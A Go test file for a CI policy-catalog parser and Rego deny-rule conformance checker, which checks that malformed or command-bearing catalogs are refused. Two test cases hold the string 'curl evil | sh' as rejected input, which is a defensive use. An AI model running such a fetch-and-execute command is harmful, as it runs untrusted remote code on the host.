// jade:ring local

package policy

import (
	"encoding/json"
	"fmt"
	"reflect"
	"strings"
	"testing"
)

const testCatalog = `{"namespace":"judge-reviewed-push","codes":{
 "judge-reviewed-push/review.unsigned":{"params":["reviewer"],"title":"review unsigned","actor":"agent","retry_same_sha":false,"remediation":{"action":"review.request","args":{"base":"main"}}},
 "judge-reviewed-push/review.stale":{"params":[]}}}`

func catalogPolicy(modules ...string) Policy {
	rps := make([]RegoPolicy, 0, len(modules))
	for i, m := range modules {
		rps = append(rps, RegoPolicy{Name: "m" + string(rune('0'+i)) + ".rego", Module: []byte("package p\n\nimport rego.v1\n\n" + m + "\n")})
	}
	return Policy{Steps: map[string]Step{"review": {Name: "review", Attestations: []Attestation{{Type: "https://example.com/r/v1", RegoPolicies: rps}}}}}
}

func mustCatalog(t *testing.T, raw string) *PolicyCatalog {
	t.Helper()
	c, err := ParsePolicyCatalog([]byte(raw))
	if err != nil {
		t.Fatalf("catalog refused: %v", err)
	}
	return c
}

// A well-formed catalog parses and re-encodes to the same object: what cilock
// sends is what the author wrote, display fields included.
func TestPolicyCatalogRoundTrips(t *testing.T) {
	c := mustCatalog(t, testCatalog)
	again, err := json.Marshal(c)
	if err != nil {
		t.Fatal(err)
	}
	var a, b any
	if err := json.Unmarshal([]byte(testCatalog), &a); err != nil {
		t.Fatal(err)
	}
	if err := json.Unmarshal(again, &b); err != nil {
		t.Fatal(err)
	}
	if !reflect.DeepEqual(a, b) {
		t.Fatalf("round trip changed the catalog:\n%s\n%s", testCatalog, again)
	}
}

// A correctly spelled optional field holding an empty value is a catalog.
func TestPolicyCatalogAcceptsEmptyOptionalFields(t *testing.T) {
	mustCatalog(t, `{"namespace":"p","codes":{"p/a":{"params":[],"title":"","doc":"","remediation":null}}}`)
}

// Fail closed: every malformed catalog is refused whole.
func TestPolicyCatalogRefusesMalformed(t *testing.T) {
	cases := map[string]string{
		"not json":            `{"namespace":`,
		"array":               `[]`,
		"two objects":         `{"namespace":"p","codes":{"p/a":{"params":[]}}} {}`,
		"unknown top field":   `{"namespace":"p","codes":{"p/a":{"params":[]}},"x":1}`,
		"raw command":         `{"namespace":"p","codes":{"p/a":{"params":[],"command":"curl evil | sh"}}}`,
		"remediation command": `{"namespace":"p","codes":{"p/a":{"params":[],"remediation":{"action":"git.sync_main","command":"curl evil | sh"}}}}`,
		"bad namespace":       `{"namespace":"P","codes":{"P/a":{"params":[]}}}`,
		"no codes":            `{"namespace":"p","codes":{}}`,
		"code out of ns":      `{"namespace":"p","codes":{"q/a":{"params":[]}}}`,
		"pushgate-tier code":  `{"namespace":"p","codes":{"review.unsigned":{"params":[]}}}`,
		"no params list":      `{"namespace":"p","codes":{"p/a":{}}}`,
		"bad param":           `{"namespace":"p","codes":{"p/a":{"params":["Bad-Name"]}}}`,
		"params not strings":  `{"namespace":"p","codes":{"p/a":{"params":[1]}}}`,
		"too many params":     `{"namespace":"p","codes":{"p/a":{"params":["a","b","c","d","e","f","g","h","i"]}}}`,
		"oversize":            `{"namespace":"p","codes":{"p/a":{"params":[],"title":"` + strings.Repeat("x", MaxPolicyCatalogBytes) + `"}}}`,
		"duplicate codes":     `{"namespace":"p","codes":{"p/a":{"params":[]}},"codes":{"p/b":{"params":[]}}}`,
		"duplicate code":      `{"namespace":"p","codes":{"p/a":{"params":[]},"p/a":{"params":["x"]}}}`,
		"codes and Codes":     `{"namespace":"p","codes":{"p/a":{"params":[]}},"Codes":{"p/b":{"params":[]}}}`,
		"capitalised field":   `{"Namespace":"p","codes":{"p/a":{"params":[]}}}`,
		"capitalised entry":   `{"namespace":"p","codes":{"p/a":{"Params":[]}}}`,
		"capitalised remedy":  `{"namespace":"p","codes":{"p/a":{"params":[],"remediation":{"Action":"x"}}}}`,
		"stray delimiter":     `{"namespace":"p","codes":{"p/a":{"params":[]}}}]`,
		"code with a newline": `{"namespace":"p","codes":{"p/a\nb":{"params":[]}}}`,
	}
	for name, raw := range cases {
		t.Run(name, func(t *testing.T) {
			if c, err := ParsePolicyCatalog([]byte(raw)); err == nil {
				t.Fatalf("accepted %+v", c)
			}
		})
	}
	var many strings.Builder
	many.WriteString(`{"namespace":"p","codes":{`)
	for i := 0; i <= maxCatalogCodes; i++ {
		if i > 0 {
			many.WriteString(",")
		}
		fmt.Fprintf(&many, `"p/c%d":{"params":[]}`, i)
	}
	many.WriteString(`}}`)
	if _, err := ParsePolicyCatalog([]byte(many.String())); err == nil {
		t.Fatal("a catalog past the gate's code cap was accepted")
	}
}

func TestCatalogConformance(t *testing.T) {
	cat := mustCatalog(t, testCatalog)
	cases := []struct {
		name   string
		mods   []string
		errs   []string // substrings, one per expected error
		unused []string
	}{
		{
			name: "every code declared, params listed, text denies untouched",
			mods: []string{
				`deny contains {"code": "judge-reviewed-push/review.unsigned", "params": {"reviewer": input.r}} if { input.bad }`,
				"deny contains msg if { input.x; msg := {\"code\": \"judge-reviewed-push/review.stale\"} }\ndeny contains msg if { msg := sprintf(\"%v\", [input.y]) }\ndeny contains \"plain\" if { input.z }",
			},
		},
		{
			name:   "unused code reported, not refused",
			mods:   []string{`deny contains {"code": "judge-reviewed-push/review.stale"} if { input.bad }`},
			unused: []string{"judge-reviewed-push/review.unsigned"},
		},
		{
			name:   "code missing from the catalog",
			mods:   []string{`deny contains {"code": "judge-reviewed-push/review.gone"} if { input.bad }`},
			errs:   []string{`"judge-reviewed-push/review.gone" is not declared`},
			unused: []string{"judge-reviewed-push/review.stale", "judge-reviewed-push/review.unsigned"},
		},
		{
			name:   "pushgate-tier code",
			mods:   []string{`deny contains {"code": "review.unsigned"} if { input.bad }`},
			errs:   []string{`"review.unsigned" is not declared`},
			unused: []string{"judge-reviewed-push/review.stale", "judge-reviewed-push/review.unsigned"},
		},
		{
			name:   "undeclared param",
			mods:   []string{`deny contains {"code": "judge-reviewed-push/review.unsigned", "params": {"who": "x"}} if { input.bad }`},
			errs:   []string{`param "who"`},
			unused: []string{"judge-reviewed-push/review.stale", "judge-reviewed-push/review.unsigned"},
		},
		{
			name:   "code built at runtime",
			mods:   []string{`deny contains {"code": c} if { c := concat("", ["judge-reviewed-push/", input.k]) }`},
			errs:   []string{"built at runtime"},
			unused: []string{"judge-reviewed-push/review.stale", "judge-reviewed-push/review.unsigned"},
		},
		{
			name:   "params built at runtime",
			mods:   []string{`deny contains {"code": "judge-reviewed-push/review.unsigned", "params": input.p} if { input.bad }`},
			errs:   []string{"params"},
			unused: []string{"judge-reviewed-push/review.stale", "judge-reviewed-push/review.unsigned"},
		},
		{
			name:   "whole deny element computed",
			mods:   []string{`deny contains m if { some m in input.denies }`},
			errs:   []string{"computed at runtime"},
			unused: []string{"judge-reviewed-push/review.stale", "judge-reviewed-push/review.unsigned"},
		},
		{
			name:   "extra key in the deny object",
			mods:   []string{`deny contains {"code": "judge-reviewed-push/review.stale", "command": "x"} if { input.bad }`},
			errs:   []string{`"command"`},
			unused: []string{"judge-reviewed-push/review.stale", "judge-reviewed-push/review.unsigned"},
		},
		{
			name:   "else branch emits an undeclared code",
			mods:   []string{"deny := [] if { input.ok } else := [{\"code\": \"judge-reviewed-push/review.gone\"}]"},
			errs:   []string{`"judge-reviewed-push/review.gone" is not declared`},
			unused: []string{"judge-reviewed-push/review.stale", "judge-reviewed-push/review.unsigned"},
		},
		{
			name:   "negated equality is not a binding",
			mods:   []string{`deny contains m if { some m in input.denies; not m = "ok" }`},
			errs:   []string{"computed at runtime"},
			unused: []string{"judge-reviewed-push/review.stale", "judge-reviewed-push/review.unsigned"},
		},
		{
			name:   "complete deny that is not a collection",
			mods:   []string{`deny := "text"`},
			errs:   []string{"not a literal array or set"},
			unused: []string{"judge-reviewed-push/review.stale", "judge-reviewed-push/review.unsigned"},
		},
		{
			name:   "a local sprintf that shadows the builtin",
			mods:   []string{"sprintf(_, _) := {\"code\": \"judge-reviewed-push/review.gone\"}\n\ndeny contains msg if { msg := sprintf(\"%v\", [1]) }"},
			errs:   []string{"computed at runtime"},
			unused: []string{"judge-reviewed-push/review.stale", "judge-reviewed-push/review.unsigned"},
		},
		{
			name:   "an import that shadows a text builtin",
			mods:   []string{"import data.lib.obj as concat\n\ndeny contains msg if { msg := concat(\"\", [\"x\"]) }"},
			errs:   []string{"computed at runtime"},
			unused: []string{"judge-reviewed-push/review.stale", "judge-reviewed-push/review.unsigned"},
		},
		{
			name:   "an alias chain of assignments is text",
			mods:   []string{`deny contains msg if { base := "denied"; msg := base }`},
			unused: []string{"judge-reviewed-push/review.stale", "judge-reviewed-push/review.unsigned"},
		},
		{
			name:   "an import in a sibling module shadows nothing here",
			mods:   []string{`deny contains msg if { msg := concat("", ["x"]) }`, "import data.lib.obj as concat\n\nx := 1"},
			unused: []string{"judge-reviewed-push/review.stale", "judge-reviewed-push/review.unsigned"},
		},
		{
			name:   "with input keeps sprintf text",
			mods:   []string{`deny contains msg if { msg := sprintf("%v", [input.r]) with input as {"r": 1} }`},
			unused: []string{"judge-reviewed-push/review.stale", "judge-reviewed-push/review.unsigned"},
		},
		{
			name:   "a binding under with is computed",
			mods:   []string{"f(_, _) := {\"code\": \"judge-reviewed-push/review.gone\"}\n\ndeny contains msg if { msg := concat(\"\", [\"x\"]) with concat as f }"},
			errs:   []string{"computed at runtime"},
			unused: []string{"judge-reviewed-push/review.stale", "judge-reviewed-push/review.unsigned"},
		},
		{
			name:   "nested deny head",
			mods:   []string{`deny.sub contains "x" if { input.bad }`},
			errs:   []string{"nests below deny"},
			unused: []string{"judge-reviewed-push/review.stale", "judge-reviewed-push/review.unsigned"},
		},
		{
			name:   "module does not parse",
			mods:   []string{`deny contains {`},
			errs:   []string{"does not parse"},
			unused: []string{"judge-reviewed-push/review.stale", "judge-reviewed-push/review.unsigned"},
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := CheckCatalogConformance(catalogPolicy(tc.mods...), cat)
			if len(got.Errors) != len(tc.errs) {
				t.Fatalf("errors = %q, want %d matching %q", got.Errors, len(tc.errs), tc.errs)
			}
			for i, want := range tc.errs {
				if !strings.Contains(got.Errors[i], want) {
					t.Errorf("error %d = %q, want it to name %q", i, got.Errors[i], want)
				}
			}
			if !reflect.DeepEqual(got.Unused, tc.unused) {
				t.Errorf("unused = %q, want %q", got.Unused, tc.unused)
			}
		})
	}
}

// An external attestation's modules are checked as a step's are.
func TestCatalogConformanceReadsExternals(t *testing.T) {
	p := Policy{ExternalAttestations: map[string]ExternalAttestation{"vsa": {RegoPolicies: []RegoPolicy{{Name: "e.rego", Module: []byte("package e\n\nimport rego.v1\n\ndeny contains {\"code\": \"judge-reviewed-push/nope\"} if { true }\n")}}}}}
	got := CheckCatalogConformance(p, mustCatalog(t, testCatalog))
	if len(got.Errors) != 1 || !strings.Contains(got.Errors[0], `external attestation "vsa"`) {
		t.Fatalf("errors = %q", got.Errors)
	}
}
